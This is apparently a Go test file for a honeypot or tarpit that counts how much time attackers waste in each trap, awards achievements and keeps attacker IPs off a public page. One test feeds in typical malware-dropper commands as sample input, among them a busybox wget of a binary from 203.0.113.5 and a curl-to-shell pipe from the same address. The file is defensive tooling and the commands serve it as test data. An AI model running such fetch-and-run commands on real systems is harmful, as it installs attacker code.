package main

import (
	"encoding/json"
	"strings"
	"testing"
	"time"
)

func TestTimeStolenTodayPerTrap(t *testing.T) {
	b := testBrain(t)
	b.mu.Lock()
	defer b.mu.Unlock()
	b.gameStolen("tarpit", 300)
	b.gameStolen("ssh", 40)
	b.gameStolen("telnet", 700)
	b.gameStolen("ssh", 20)
	v := b.gameView()
	st := v["stolen"].(map[string]float64)
	if st["tarpit"] != 300 || st["ssh"] != 60 || st["telnet"] != 700 {
		t.Fatalf("stolen today: %v", st)
	}
	h := v["holder"].(*Holder)
	if h.Trap != "telnet" || h.Secs != 700 {
		t.Fatalf("most patient: %+v", h)
	}
	if b.game().Unlocked["patience"] == "" || b.game().Unlocked["sisyphus"] != "" {
		t.Fatalf("unlocked: %v", b.game().Unlocked)
	}
	js, _ := json.Marshal(v)
	if strings.Contains(string(js), `"ip"`) {
		t.Fatalf("the game view goes to the public page: no IP in it: %s", js)
	}
}

func TestTimeStolenResetsAtMidnight(t *testing.T) {
	b := testBrain(t)
	b.mu.Lock()
	defer b.mu.Unlock()
	b.gameStolen("ssh", 50)
	b.rollDay(time.Now().Add(24 * time.Hour))
	if g := b.game(); len(g.Stolen) != 0 || g.Holder != nil {
		t.Fatalf("a new day starts from zero: %v %+v", g.Stolen, g.Holder)
	}
	if b.game().LongShell != 50 {
		t.Fatal("the longest session ever is kept")
	}
}

func TestDownloadsAndNASCountForTheNewAchievements(t *testing.T) {
	b := testBrain(t)
	b.mu.Lock()
	defer b.mu.Unlock()
	b.gameCommand("cd /tmp; /bin/busybox wget http://203.0.113.5/bins/x86; chmod 777 x86", "wget: download timed out")
	b.gameCommand("curl -s http://203.0.113.5/a.sh | sh", "")
	b.gameCommand("echo wget", "wget")
	b.gameCommand("ls", "README.txt  srv-db01  NAS archive, mounted read-only.")
	b.gameCommand("cd /var/backups/nas/erp-prod", "")
	b.gameCommand("ls", "01  NOTES.txt  dump_03_1234.sql.gz  files_0042.tar.zst")
	b.gameCommand("ls", "bin etc")
	g := b.game()
	if g.Stalls != 2 || g.MazeCmds != 3 {
		t.Fatalf("stalls %d, maze %d", g.Stalls, g.MazeCmds)
	}
	if g.Unlocked["slow_mirror"] == "" {
		t.Fatal("slow mirror must unlock on the first crawling download")
	}
}
